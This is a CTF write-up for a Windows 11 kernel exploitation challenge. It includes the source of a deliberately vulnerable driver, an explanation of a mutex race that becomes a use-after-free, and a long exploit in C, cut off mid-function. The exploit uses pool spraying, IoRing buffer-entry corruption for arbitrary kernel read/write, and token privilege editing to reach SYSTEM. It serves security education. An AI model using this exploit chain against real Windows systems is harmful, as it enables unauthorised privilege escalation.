---
title: FATTY
date: 2027-1-1
tags: 
- pwn
- author-fs
categories: Windows Kernel Pwn
---

by {% person fs %}

I was meant to write a challenge for BlahajCTF 2026 which I did, however I scrapped it since it might've been too much for a finals challenge. Still, I wanna make a writeup about this since i feel like it's a nice intro to the windows kernel. Anyway, some context: This challenge is meant to be tried on windows 11 24h2 and onwards (that means no ntquerysysteminformation for easy kaslr leaks and you should not rely on prefetch based attacks for kaslr leaks). Instead, one of the intentions of this challenge is to show that you don't need kaslr to pwn the kernel. Without further ado, let's talk about the source code.

```c
#pragma warning(disable: 4200)

#include <ntifs.h>
#include <ip2string.h>
#include <wdm.h>

#define IOCTL_CREATE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_NEITHER, FILE_ANY_ACCESS)
#define IOCTL_FREE   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_NEITHER, FILE_ANY_ACCESS)
#define IOCTL_WRITE  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_NEITHER, FILE_ANY_ACCESS)

#define MIN_LENGTH 0x20

typedef struct _FATOBJECT {
	UINT64 MAGIC;
	ULONG IPADDRESS;
	USHORT PORT;
	KMUTEX *mutex;
	ULONG length;
	DWORD32 tag;
	char buffer[];

}FATOBJECT,*PFATOBJECT;

NTSTATUS FATDRIVEROPENCLOSE(_In_ PDEVICE_OBJECT DeviceObject, _In_ PIRP Irp);
NTSTATUS FATDRIVERIOCTL(_In_ PDEVICE_OBJECT DeviceObject, _In_ PIRP Irp);

int validateContext(PFATOBJECT ctx) {
	if (ctx->MAGIC != 0xe0000000) {
		return -1;
	}
	UCHAR a = (UCHAR)(ctx->IPADDRESS >> 24);
	UCHAR b = (UCHAR)(ctx->IPADDRESS >> 16);
	UCHAR c = (UCHAR)(ctx->IPADDRESS >> 8);
	UCHAR d = (UCHAR)(ctx->IPADDRESS);

	if (a != 0x7f || b != 0 || c != 0 || d != 0x1) {
		return -1;
	}
	if (ctx->PORT <= 0x1000) {
		return -1;
	}
	return 0;

}

void FATDRIVERUNLOAD(PDRIVER_OBJECT DriverObject) {
	UNICODE_STRING symLink = RTL_CONSTANT_STRING(L"\\??\\FATTYDRIVER");
	IoDeleteSymbolicLink(&symLink);
	IoDeleteDevice(DriverObject->DeviceObject);
}


NTSTATUS FATDRIVEROPENCLOSE(_In_ PDEVICE_OBJECT DeviceObject, _In_ PIRP irp) {
	UNREFERENCED_PARAMETER(DeviceObject);
	PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(irp);
	if (stack->MajorFunction== IRP_MJ_CLOSE) {
		PFATOBJECT ctx = stack->FileObject->FsContext;
		if (ctx) {
			if (ctx->mutex) {
				ExFreePoolWithTag(ctx->mutex, 'KMTX');
			}
			ExFreePoolWithTag(ctx, ctx->tag);
			stack->FileObject->FsContext = NULL;
		}
	}
	irp->IoStatus.Information = 0;
	irp->IoStatus.Status = STATUS_SUCCESS;
	IoCompleteRequest(irp, IO_NO_INCREMENT);
	return STATUS_SUCCESS;

}

NTSTATUS FATDRIVERIOCTL(_In_ PDEVICE_OBJECT DeviceObject, _In_ PIRP irp)
{
	UNREFERENCED_PARAMETER(DeviceObject);

	PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(irp);
	NTSTATUS status = STATUS_INVALID_PARAMETER;

	switch (stack->Parameters.DeviceIoControl.IoControlCode) {
	case IOCTL_CREATE:
	{
		UINT64* userBuffer = (UINT64*)stack->Parameters.DeviceIoControl.Type3InputBuffer;
		DWORD32 length = (DWORD32)stack->Parameters.DeviceIoControl.InputBufferLength;
		if (stack->FileObject->FsContext) { status = STATUS_INVALID_PARAMETER; goto cleanup; }
		if (length <= MIN_LENGTH) {
			status= STATUS_BUFFER_TOO_SMALL;
			goto cleanup;
		}
		if (!IoAllocateMdl(userBuffer, length, FALSE, FALSE, irp)) {
			status= STATUS_INSUFFICIENT_RESOURCES;
			goto cleanup;
		}
		MmProbeAndLockPages(irp->MdlAddress, irp->RequestorMode, IoWriteAccess);
		void* systemaddr = MmGetSystemAddressForMdlSafe(irp->MdlAddress, NormalPagePriority);
		if (!systemaddr) {
			status=  STATUS_INSUFFICIENT_RESOURCES;
			goto cleanup;
		}
		ULONG tag = *(ULONG*)((char*)systemaddr+0x10);
		if (tag == 0) { tag = 'FATO'; }
		PFATOBJECT ctx = ExAllocatePool2(0X41, length, tag);
		if (!ctx) {
			status = STATUS_INSUFFICIENT_RESOURCES;
			goto cleanup;
		}
		memmove(ctx, systemaddr, length);
		ctx->length = length;
		ctx->tag = tag;
		if (validateContext(ctx) < 0) {
			ExFreePoolWithTag(ctx, ctx->tag);
			status= STATUS_INVALID_PARAMETER;
			goto cleanup;
		}
		ctx->mutex = ExAllocatePool2(0x61, sizeof(KMUTEX), 'KMTX');
		if (!ctx->mutex) {
			ExFreePoolWithTag(ctx, ctx->tag);
			status = STATUS_INSUFFICIENT_RESOURCES;
			goto cleanup;
		}
		KeInitializeMutex(ctx->mutex,0);
		stack->FileObject->FsContext = ctx;
		status = STATUS_SUCCESS;
		goto cleanup;
	}
	case IOCTL_FREE:
	{
		PFATOBJECT ctx = stack->FileObject->FsContext;
		if (ctx) {
			PKMUTEX mutx = ctx->mutex;
			DWORD32 tag = ctx->tag;
			KeWaitForSingleObject(mutx, Executive, KernelMode, FALSE, NULL);
			stack->FileObject->FsContext = 0;
			ctx->mutex = 0;
			KeReleaseMutex(mutx, FALSE);
			ExFreePoolWithTag(ctx, tag);
		}
		status = STATUS_SUCCESS;
		goto cleanup;

	} 
	case IOCTL_WRITE:
	{
		PFATOBJECT ctx = stack->FileObject->FsContext;
		PVOID outbuf = irp->UserBuffer;
		DWORD32 length = stack->Parameters.DeviceIoControl.OutputBufferLength;
		if (!outbuf || !ctx) {
			status = STATUS_INVALID_PARAMETER;
			goto cleanup;
		}
		if (length > ctx->length - MIN_LENGTH) {
			status = STATUS_BUFFER_OVERFLOW;
			goto cleanup;
		}
		PKMUTEX mutex = ctx->mutex;
		KeWaitForSingleObject(mutex, Executive, KernelMode, FALSE, NULL);
		if (!IoAllocateMdl(outbuf, length, FALSE, FALSE, irp)) {
			status = STATUS_INSUFFICIENT_RESOURCES;
			KeReleaseMutex(mutex, FALSE);
			goto cleanup;
		}
		MmProbeAndLockPages(irp->MdlAddress, irp->RequestorMode, IoWriteAccess);
		void* systemaddr = MmGetSystemAddressForMdlSafe(irp->MdlAddress, NormalPagePriority);
		if (!systemaddr) {
			KeReleaseMutex(mutex, FALSE);
			status = STATUS_INSUFFICIENT_RESOURCES;
			goto cleanup;
		}
		memcpy(ctx->buffer, systemaddr, length);
		KeReleaseMutex(mutex, FALSE);
		status = STATUS_SUCCESS;
		goto cleanup;
	}
	}
cleanup:
	if (irp->MdlAddress) {
		MmUnlockPages(irp->MdlAddress);
		IoFreeMdl(irp->MdlAddress);
		irp->MdlAddress = 0;
	}
	irp->IoStatus.Status = status;
	IoCompleteRequest(irp, IO_NO_INCREMENT);
	return status;
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
	UNREFERENCED_PARAMETER(DriverObject);
	UNREFERENCED_PARAMETER(RegistryPath);
	UNICODE_STRING devName = RTL_CONSTANT_STRING(L"\\Device\\FATTYDRIVER");
	UNICODE_STRING symLink = RTL_CONSTANT_STRING(L"\\??\\FATTYDRIVER");
	PDEVICE_OBJECT devObj = NULL;
	NTSTATUS status = IoCreateDevice(
		DriverObject, 0, &devName, FILE_DEVICE_UNKNOWN, 0, FALSE, &devObj
	);
	if (!NT_SUCCESS(status)) return status;
	status = IoCreateSymbolicLink(&symLink, &devName);
	if (!NT_SUCCESS(status)) {
		IoDeleteDevice(devObj);
		return status;
	}
	DriverObject->DriverUnload = FATDRIVERUNLOAD;
	DriverObject->MajorFunction[IRP_MJ_CREATE] = FATDRIVEROPENCLOSE;
	DriverObject->MajorFunction[IRP_MJ_CLOSE] = FATDRIVEROPENCLOSE;
	DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = FATDRIVERIOCTL;
	return STATUS_SUCCESS;
}
```

We see that we have access to only one ctx object of type FATOBJECT and when we call the IOCTL_CREATE, it takes in a MAGIC value, validates the IP_ADDRESS,PORT provided , stores user supplied buffer and total length of the object, as well as a pointer to the mutex used when accessing certain data in the object or freeing it. It also allocates the object in the NonPagedPoolNX so that ruins the usage of certain windows objects for exploitation like using ALPC or WNF objects. But we still have NPFS DQEs to use. But before we get into allat, we need to first locate the vuln.

While the vuln might not seem obvious at first, there's actually a subtle race condition due to improper usage of mutexes between IOCTL_WRITE and IOCTL_FREE. You see when KeWaitForSingleObject is called in the kernel on a KMUTEX, the thread will wait for a while till it acquire the mutex. Now let's say in the period it waits, we call SuspendThread on it. Since SuspendThread will pause on naturally blocking points of the kernel (such as the acquiring of a mutex), this would mean the thread would be paused forever. Now, say we created a bunch of threads (like more than 100 threads) just calling IOCTL_WRITE repeatedly and a victim thread calling IOCTL_WRITE, it's very likely the victim thread would have to wait a while due to the 100 threads that keep trying to acquire the mutex, and by extending this waiting window, we can reliably call SuspendThread on the victim thread to pause it indefinitely. 

Now that it's paused, we can call IOCTL_FREE in another thread, which frees ctx but wait it nulls FsContext which would cause an issue in IOCTL_WRITE. Actually, it won't because by the time the victim thread is paused, it would have been referenced a cached ctx pointer value from FsContext as it refrences this before acquiring the mutex.

So, now we have converted this race condition into a reliable UAF. What do we do now? The buffer contents that we control is after a certain offset from FATOBJECT so even if we overalpped the freed UAF FATOBJECT object with a DATA_QUEUE_ENTRY (DQE), we can't really control DQE->Flink or Blink or DQE->IRP pointer. But there is something else we can control. Looking at the DQE object 

```c
typedef struct _NP_DATA_QUEUE_ENTRY {
    LIST_ENTRY NextEntry;               // 0x00: Doubly-linked list pointers (Flink / Blink)
    PIRP Irp;                           // 0x10: Pointer to associated IRP (used in unbuffered mode)
    PSECURITY_CLIENT_CONTEXT SecurityContext; // 0x18: Client impersonation/security context
    ULONG EntryType;                    // 0x20: 0 = Buffered, 1 = Unbuffered
    ULONG QuotaInEntry;                 // 0x24: Amount of pipe quota charged to this entry
    ULONG DataSize;                     // 0x28: Size of the data payload in bytes
    ULONG Reserved;                     // 0x2C: Padding / alignment
    char Data[];                        // 0x30: Inline data buffer (for EntryType == 0)
} NP_DATA_QUEUE_ENTRY, *PNP_DATA_QUEUE_ENTRY;
```

We control everything after the 0x20 offset so we could fake DataSize and try to achieve an oob read by calling PeakNamedPipe. Okay but how do we even set up this environment in the kernel? The windows new segment allocator has LFH which has randomization (so u cant js create 1 DQE and free to reclaim it) meaning we must spray a bunch of DQEs in the kernel of a certain size (i chose 0x80 but there's a reason to that which I'll get to later) to basically fill up the LFH bucket, free 1 NPFS DQE and immediately reclaim with a FATOBJECT then trigger the race condition to cause the UAF and only after that, we call ResumeThread to overwrite DataSize to a value much greater than 0x80 to read into other objects.

But what other objects can we even target that'll be useful? There comes windows IORING_OBJECT. Now, recently this has become a hot exploitation target as faking one of these by pointing RegBuffers (see full struct below) to a fake array of IOP_MC_BUFFER_ENTRY structures in userland helps you get arbitrary read and write in the kernel via IOP_MC_BUFFER_ENTRY->Address (NOTE: I strongly recommend you read about this technique and relevant PoCs revolving around this technique since it's been documented pretty clearly by professionals by this point. If you don't, uhh, the next few lines + the exploit code might not really make sense). 

However, RegBuffers array is allocated in the paged pool so we can't blatantly write there and even though the IORING_OBJECT is allocated in the NonPagedPoolNX, well, trying to fake the pointers before RegBuffer is hard (I'm actually very doubtful if this is possible even if you used oob read to leak other IORING_OBJECT structs adjacent to DQE since I don't know if windows will complain of 2 IORING objects sharing the same submission/completion queue/MDL and what not but hey if you manage to get it work, do share). 

```c
struct _IORING_OBJECT
{
    SHORT Type;                                                             //0x0
    SHORT Size;                                                             //0x2
    struct _NT_IORING_INFO UserInfo;                                        //0x8
    VOID* Section;                                                          //0x38
    struct _NT_IORING_SUBMISSION_QUEUE* SubmissionQueue;                    //0x40
    struct _MDL* CompletionQueueMdl;                                        //0x48
    struct _NT_IORING_COMPLETION_QUEUE* CompletionQueue;                    //0x50
    ULONGLONG ViewSize;                                                     //0x58
    LONG InSubmit;                                                          //0x60
    ULONGLONG CompletionLock;                                               //0x68
    ULONGLONG SubmitCount;                                                  //0x70
    ULONGLONG CompletionCount;                                              //0x78
    ULONGLONG CompletionWaitUntil;                                          //0x80
    struct _KEVENT CompletionEvent;                                         //0x88
    UCHAR SignalCompletionEvent;                                            //0xa0
    struct _KEVENT* CompletionUserEvent;                                    //0xa8
    ULONG RegBuffersCount;                                                  //0xb0
    struct _IOP_MC_BUFFER_ENTRY** RegBuffers;                               //0xb8
    ULONG RegFilesCount;                                                    //0xc0
    VOID** RegFiles;                                                        //0xc8
}; 
```


However, there is another object that we can try faking which is the _IOP_MC_BUFFER_ENTRY itself as it's much easier to fake the values inside that struct and it's allocated in the NonPagedPoolNX (You can verify this by tracing through NtSubmitIoRing).

```c
//0x80 bytes (sizeof)
struct _IOP_MC_BUFFER_ENTRY
{
    USHORT Type;                                                            //0x0
    USHORT Reserved;                                                        //0x2
    ULONG Size;                                                             //0x4
    LONG ReferenceCount;                                                    //0x8
    enum _IOP_MC_BUFFER_ENTRY_FLAGS Flags;                                  //0xc
    struct _LIST_ENTRY GlobalDataLink;                                      //0x10
    VOID* Address;                                                          //0x20
    ULONG Length;                                                           //0x28
    CHAR AccessMode;                                                        //0x2c
    LONG MdlRef;                                                            //0x30
    struct _MDL* Mdl;                                                       //0x38
    struct _KEVENT MdlRundownEvent;                                         //0x40
    ULONGLONG* PfnArray;                                                    //0x58
    struct _IOP_MC_BE_PAGE_NODE PageNodes[1];                               //0x60
}; 
```
Anyway, we can see that if we were to overlap our UAF object with _IOP_MC_BUFFER_ENTRY instead, we can just corrupt Address and Length easily achieve arbitrary read/write and we won't have to worry about the first few fields of the struct since IOCTL_WRITE writes past 0x20 (corrupting GlobalDataLink is inevitable but honestly once you privesc, just don't close the exploit process and you won't get any BSOD). On top of that, _IOP_MC_BUFFER_ENTRY has a MDL pointer and a MDL struct has an _EPROCESS pointer (which belongs to the exploit process btw).

```c
struct _MDL
{
    struct _MDL* Next;                                                      //0x0
    SHORT Size;                                                             //0x8
    SHORT MdlFlags;                                                         //0xa
    struct _EPROCESS* Process;                                              //0x10
    VOID* MappedSystemVa;                                                   //0x18
    VOID* StartVa;                                                          //0x20
    ULONG ByteCount;                                                        //0x28
    ULONG ByteOffset;                                                       //0x2c
}; 
```

This means if we used our oob read to leak adjacent _IOP_MC_BUFFER_ENTRY objects, we can grab the leaked MDL pointer, trigger the race condition again by causing a UAF but this time, instead of overlapping with a DQE, we overlap with a _IOP_MC_BUFFER_ENTRY, make Address point to the MDL pointer+0x10 and set length to anything above 0x8 bytes, trigger the arbitrary read by calling `BuildIoRingWriteFile(ior[i].ring, handleRef, bufferRef, 8, 0, FILE_WRITE_FLAGS_NONE, NULL, IOSQE_FLAGS_NONE);` and  `ReadFile(g_arbReadFile, outputbuffer, 8, &num, NULL);` (handleRef points to g_arbReadFile btw) which will contain the leaked eprocess pointer. We can then repeat the race and this time point Address to be EPROCESS->_Token to leak the address of our exploit process's token. 

```C
copy
//0x498 bytes (sizeof)
struct _TOKEN
{
    struct _TOKEN_SOURCE TokenSource;                                       //0x0
    struct _LUID TokenId;                                                   //0x10
    struct _LUID AuthenticationId;                                          //0x18
    struct _LUID ParentTokenId;                                             //0x20
    union _LARGE_INTEGER ExpirationTime;                                    //0x28
    struct _ERESOURCE* TokenLock;                                           //0x30
    struct _LUID ModifiedId;                                                //0x38
    struct _SEP_TOKEN_PRIVILEGES Privileges;                                //0x40
    struct _SEP_AUDIT_POLICY AuditPolicy;                                   //0x58
    ULONG SessionId;                                                        //0x78
    ULONG UserAndGroupCount;                                                //0x7c
    ULONG RestrictedSidCount;                                               //0x80
    ULONG VariableLength;                                                   //0x84
    ULONG DynamicCharged;                                                   //0x88
    ULONG DynamicAvailable;                                                 //0x8c
    ULONG DefaultOwnerIndex;                                                //0x90
    struct _SID_AND_ATTRIBUTES* UserAndGroups;                              //0x98
    struct _SID_AND_ATTRIBUTES* RestrictedSids;                             //0xa0
    VOID* PrimaryGroup;                                                     //0xa8
    ULONG* DynamicPart;                                                     //0xb0
    struct _ACL* DefaultDacl;                                               //0xb8
    enum _TOKEN_TYPE TokenType;                                             //0xc0
    enum _SECURITY_IMPERSONATION_LEVEL ImpersonationLevel;                  //0xc4
    ULONG TokenFlags;                                                       //0xc8
    UCHAR TokenInUse;                                                       //0xcc
    ULONG IntegrityLevelIndex;                                              //0xd0
    ULONG MandatoryPolicy;                                                  //0xd4
    struct _SEP_LOGON_SESSION_REFERENCES* LogonSession;                     //0xd8
    struct _LUID OriginatingLogonSession;                                   //0xe0
    struct _SID_AND_ATTRIBUTES_HASH SidHash;                                //0xe8
    struct _SID_AND_ATTRIBUTES_HASH RestrictedSidHash;                      //0x1f8
    struct _AUTHZBASEP_SECURITY_ATTRIBUTES_INFORMATION* pSecurityAttributes; //0x308
    VOID* Package;                                                          //0x310
    struct _SID_AND_ATTRIBUTES* Capabilities;                               //0x318
    ULONG CapabilityCount;                                                  //0x320
    struct _SID_AND_ATTRIBUTES_HASH CapabilitiesHash;                       //0x328
    struct _SEP_LOWBOX_NUMBER_ENTRY* LowboxNumberEntry;                     //0x438
    struct _SEP_CACHED_HANDLES_ENTRY* LowboxHandlesEntry;                   //0x440
    struct _AUTHZBASEP_CLAIM_ATTRIBUTES_COLLECTION* pClaimAttributes;       //0x448
    VOID* TrustLevelSid;                                                    //0x450
    struct _TOKEN* TrustLinkedToken;                                        //0x458
    VOID* IntegrityLevelSidValue;                                           //0x460
    struct _SEP_SID_VALUES_BLOCK* TokenSidValues;                           //0x468
    struct _SEP_LUID_TO_INDEX_MAP_ENTRY* IndexEntry;                        //0x470
    struct _SEP_TOKEN_DIAG_TRACK_ENTRY* DiagnosticInfo;                     //0x478
    struct _SEP_CACHED_HANDLES_ENTRY* BnoIsolationHandlesEntry;             //0x480
    VOID* SessionObject;                                                    //0x488
    ULONGLONG VariablePart;                                                 //0x490
}; 
```

Now, we can perform a final race to enable SeDebugPrivilege on our exploit process's token by targetting _TOKEN->Privileges by setting address of _IOP_MC_BUFFER_ENTRY to _TOKEN->Privileges and calling `WriteFile(g_arbWriteFile, &sedebugpriv_buf, 0x18, &num, NULL);` which will write the buffer containing the modified token privileges bits to the arbwritefile handle which is then referenced by handleRef in `BuildIoRingReadFile(ior[i].ring, handleRef, bufferRef, 0x18, 0, NULL, IOSQE_FLAGS_NONE);`. 

Once we have enabled SeDebugPrivilege, we've won here since privilege escalation can happen in a number of ways, one way being creating a child process from a privileged process in Windows (such as winlogon.exe). Our child process in this case being cmd.exe that will now run as NT/AUTHORITY. Below is the exploit code that walks you through the 4 races we did to oob read into adjacent _IOP_MC_BUFFER_ENTRY, leak MDL pointer, arbitrary read MDL pointer to leak EPROCESS and _TOKEN of our exploit process, and finally arbitrary write to enable SeDebugPrivilege. Enjoy!

```c
#pragma comment(lib, "ws2_32.lib")
#include <winsock2.h>
#include <WS2tcpip.h>
#include <stdio.h>
#include <stdlib.h>
#include <Windows.h>
#include <winternl.h>
#include <intrin.h>
#include <ioringapi.h>
#include <processthreadsapi.h>
#include <tlhelp32.h>



#define LENGTHOFDQE 0x80-0x30
#define offsetToken 0x248
#define offsetpriv 0x040
#define sedebugpriv 20

#define IOCTL_CREATE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_NEITHER, FILE_ANY_ACCESS)
#define IOCTL_FREE   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_NEITHER, FILE_ANY_ACCESS)
#define IOCTL_WRITE  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_NEITHER, FILE_ANY_ACCESS)


#ifndef RTL_CONSTANT_STRING
#define RTL_CONSTANT_STRING(s) \
{ \
    sizeof(s) - sizeof((s)[0]), \
    sizeof(s), \
    (PWSTR)(s) \
}

#define RTL_CONSTANT_OBJECT_ATTRIBUTES(n, a) \
    { sizeof(OBJECT_ATTRIBUTES), NULL, n, a, NULL, NULL }

#endif


typedef NTSTATUS(NTAPI* pNtCreateFile)(
	PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES,
	PIO_STATUS_BLOCK, PLARGE_INTEGER, ULONG,
	ULONG, ULONG, ULONG, PVOID, ULONG
	);

typedef NTSTATUS(NTAPI* pNtDeviceIoControlFile)(
	HANDLE FileHandle,
	HANDLE Event,
	PIO_APC_ROUTINE ApcRoutine,
	PVOID ApcContext,
	PIO_STATUS_BLOCK IoStatusBlock,
	ULONG IoControlCode,
	PVOID InputBuffer,
	ULONG InputBufferLength,
	PVOID OutputBuffer,
	ULONG OutputBufferLength
	);

typedef NTSTATUS(NTAPI* pNtQueryInformationThread)(
	HANDLE ThreadHandle,
	ULONG  ThreadInformationClass,
	PVOID  ThreadInformation,
	ULONG  ThreadInformationLength,
	PULONG ReturnLength
	);

HANDLE hWriteThread;
HANDLE hFreeThread;


void dumpBuffer(const void* buffer, size_t size);



typedef struct _DQEHAND {
	HANDLE r;
	HANDLE w;
} DQEHAND,*PDQEHAND;

typedef struct {
	HIORING ring;
	void* buf;
} IORINGSPRAY;

IORINGSPRAY ior[0x1000];


typedef struct _WRITEARGS {
	HANDLE hVulnDriver;
	DWORD len;
	PVOID outbuffer;
	pNtDeviceIoControlFile ioctl;
}WRITEARGS;



DQEHAND ph[0x2000] = {0};

volatile BOOLEAN race1Succeeded = TRUE;
HANDLE g_sprayFile = INVALID_HANDLE_VALUE;
HANDLE g_arbReadFile = INVALID_HANDLE_VALUE;
HANDLE g_arbWriteFile = INVALID_HANDLE_VALUE;


void dumpBuffer(const void* buffer, size_t size)
{
	const unsigned char* data = (const unsigned char*)buffer;

	for (size_t i = 0; i < size; i += 16)
	{
		printf("%04zx  ", i);

		for (size_t j = 0; j < 16; j++)
		{
			if (i + j < size)
				printf("%02X ", data[i + j]);
			else
				printf("   ");
		}

		printf(" |");

		for (size_t j = 0; j < 16 && i + j < size; j++)
		{
			unsigned char c = data[i + j];
			printf("%c", (c >= 0x20 && c <= 0x7E) ? c : '.');
		}

		printf("|\n");
	}
}

void createNPFSPIPE(int index)
{
	wchar_t name[64];
	swprintf_s(name, 64, L"\\\\.\\pipe\\blahaj%d", index);

	ph[index].w = CreateNamedPipeW(
		name,
		PIPE_ACCESS_OUTBOUND | FILE_FLAG_OVERLAPPED,
		PIPE_TYPE_BYTE | PIPE_WAIT,
		1, LENGTHOFDQE, LENGTHOFDQE, 0, NULL);

	ph[index].r = CreateFileW(
		name, GENERIC_READ	,
		0, NULL, OPEN_EXISTING, 0, NULL);
}

void createNPFSENTRY(char* buf, DWORD len, int index) {
	DWORD written;
	if (!WriteFile(ph[index].w, buf, len, &written, FALSE)) {
		printf("error from creating npfs: %d\n", GetLastError())
			;
	}
}

void sprayNPFS(){
	char* buffer = malloc(LENGTHOFDQE);
	if (!buffer) { exit(-1); }
	for (int i = 0; i < 0x1000; i++) {
		printf("index: %d\n", i);
		createNPFSPIPE(i);
		*(DWORD*)buffer = i;
		createNPFSENTRY(buffer, LENGTHOFDQE,i);
		if (i == (0x1000 / 2) - 2) {
			printf("check in windbg\n");
			getchar();
		}
	}
	getchar();
}

void initFile() {
	g_sprayFile= CreateFileW(L"C:\\temp\\sprayfile.bin",
		GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ, NULL,
		CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	g_arbReadFile = CreateFileW(L"C:\\temp\\arbreadfile.bin", GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	g_arbWriteFile = CreateFileW(L"C:\\temp\\arbwritefile.bin", GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	char tmp[0x1000];
	memset(tmp, 'A', sizeof(tmp));
	DWORD written;
	WriteFile(g_sprayFile, tmp, sizeof(tmp), &written, NULL);
	WriteFile(g_arbReadFile, tmp, sizeof(tmp), &written, NULL);
}

void sprayIORING(int cnt) {
	int ok = 0;
	for (int i = 0; i < cnt; i++) {
		ior[i].buf = VirtualAlloc(NULL, 0X1000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
		if (!ior[i].buf) { continue; }
		IORING_CREATE_FLAGS flags = { 0 };
		if (FAILED(CreateIoRing(IORING_VERSION_3, flags, 4, 4, &ior[i].ring))) {
			VirtualFree(ior[i].buf, 0, MEM_RELEASE);
			ior[i].buf = NULL;
			continue;
		}
		IORING_BUFFER_INFO info = { ior[i].buf,0x1000 };
		if (FAILED(BuildIoRingRegisterBuffers(ior[i].ring, 1, &info, 0))) {
			CloseIoRing(ior[i].ring);
			VirtualFree(ior[i].buf, 0, MEM_RELEASE); ior[i].buf = NULL;
			continue;
		}
		UINT32 submitted;
		if (FAILED(SubmitIoRing(ior[i].ring, 1, 5000, &submitted))) {
			CloseIoRing(ior[i].ring); ior[i].ring = NULL;
			VirtualFree(ior[i].buf, 0, MEM_RELEASE); ior[i].buf = NULL;
			continue;
		}
		IORING_HANDLE_REF handleRef = IoRingHandleRefFromHandle(g_sprayFile);
		IORING_BUFFER_REF bufferRef = IoRingBufferRefFromIndexAndOffset(0, 0);
		if (FAILED(BuildIoRingReadFile(ior[i].ring, handleRef, bufferRef,
			0x1000, 0, (UINT_PTR)i, IOSQE_FLAGS_NONE))) {
			continue;
		}
		submitted = 0;
		if (FAILED(SubmitIoRing(ior[i].ring, 1, 5000, &submitted))) {
			continue;
		}
		IORING_CQE cqe = { 0 };
		PopIoRingCompletion(ior[i].ring, &cqe);
		ok++;
	}
	printf("ioring spray: %d/%d\n", ok);
	return ok;

}

void reclaimSpray(int count) {
	char* buf = calloc(1, LENGTHOFDQE);
	if (!buf) { printf("alloc failed\n"); return; }
	memset(buf, 'C', LENGTHOFDQE);
	DWORD written;
	int failures = 0;
	for (int i = 1; i < 1 + count && i < 0x1000; i++) {
		if (!WriteFile(ph[i].w, buf, LENGTHOFDQE, &written, NULL)) {
			failures++;
		}
	}
	printf("reclaim spray: %d sent, %d failed\n", count, failures);
	free(buf);
}

void allocateObject(HANDLE vulnDriver,pNtDeviceIoControlFile ioctl,BOOLEAN yes) {
	char* inpbuffer = calloc(1,0x1000);
	*(UINT64*)inpbuffer = 0xe0000000;
	*(UINT32*)(inpbuffer+0x8) = 0x7f000001;
	*(UINT16*)(inpbuffer + 0xc) = 0x1001;
	if (yes) {
		*(ULONG*)(inpbuffer + 0x10) = 'rFpN';
	}
	else {
		*(ULONG*)(inpbuffer + 0x10) = 0x6542634d;
	}
	IO_STATUS_BLOCK iosb = { 0 };
	NTSTATUS status=ioctl(vulnDriver, NULL, NULL, NULL, &iosb, IOCTL_CREATE, inpbuffer, 0x80, NULL, 0);
	if (status != 0) {
		printf("ioctl failed status: %d\n",status); getchar(); exit(0);
	}
}

DWORD WINAPI writeToObject(LPVOID lParam) {
	IO_STATUS_BLOCK iosb = { 0 };
	WRITEARGS* args = (WRITEARGS*)lParam;
	NTSTATUS status = args->ioctl(args->hVulnDriver, NULL, NULL, NULL, &iosb, IOCTL_WRITE, NULL, 0,args->outbuffer,args->len);
	if (status != 0) {
		printf("ioctl failed status: %d\n", status); getchar(); exit(0);
	}
	race1Succeeded = FALSE;
	printf("write status: 0x%x\n", status);
}

volatile BOOL keepSpamming=TRUE;

DWORD WINAPI contentionThread(LPVOID lParam) {
	WRITEARGS* args = (WRITEARGS*)lParam;
	IO_STATUS_BLOCK iosb = { 0 };
	while (keepSpamming) {
		args->ioctl(args->hVulnDriver, NULL, NULL, NULL, &iosb,
			IOCTL_WRITE, NULL, 0, args->outbuffer, args->len);
	}
	return 0;
}

void freeObject(HANDLE vulnDriver, pNtDeviceIoControlFile ioctl) {
	IO_STATUS_BLOCK iosb = { 0 };
	NTSTATUS status=ioctl(vulnDriver, 0, NULL, NULL, &iosb, IOCTL_FREE, NULL, 0, NULL, 0);
	if (status != 0) { printf("free failed\n"); }
	printf("succeeded freing");
}

void freeIoRingEntry(int index) {
	if (ior[index].ring) { CloseIoRing(ior[index].ring); ior[index].ring = NULL; }
	if (ior[index].buf) { VirtualFree(ior[index].buf, 0, MEM_RELEASE); ior[index].buf = NULL; }
}

ULONGLONG findMdlPointer(char* buf){
	DWORD tag = 0;
	BOOLEAN notfound = 0;
	ULONGLONG mdlptr = 0;
	DWORD covered=0;
	while (!notfound) {
		tag = *(DWORD*)(buf);
		if (tag == 0x6542634d) {
			mdlptr = *(ULONGLONG*)(buf-0x4 + 0x10 + 0x38);
			notfound = TRUE;
		}
		covered += 4;
		if (covered >= 0x1000 && !notfound) {
			printf("no mcbe around\n");
			getchar();
			exit(0);
		}
		buf += 4;
	}
	printf("found mdl pointer: %llx\n", mdlptr);
	return mdlptr;
}

//race 1 leak mdl

ULONGLONG race1(HANDLE vulndriver,pNtDeviceIoControlFile ioctl,pNtQueryInformationThread query) {
	char* outbuffer = calloc(1, 0x20);
	*(ULONG*)(outbuffer + 10) = 0x1000;
	WRITEARGS args = {
		.hVulnDriver = vulndriver,
		.len = 32 + 1,
		.outbuffer = outbuffer,
		.ioctl = ioctl
	};
	for (int i = 0; i < 100; i++) {
		CreateThread(NULL, 0, contentionThread, &args, 0, NULL);
	}
	Sleep(100);
	hWriteThread= CreateThread(NULL, 0, writeToObject, &args, 0, NULL);
	Sleep(1);
	SuspendThread(hWriteThread);
	printf("write thread handle value : %d\n", hWriteThread);
	ULONG suspendCnt = 0;
	do {
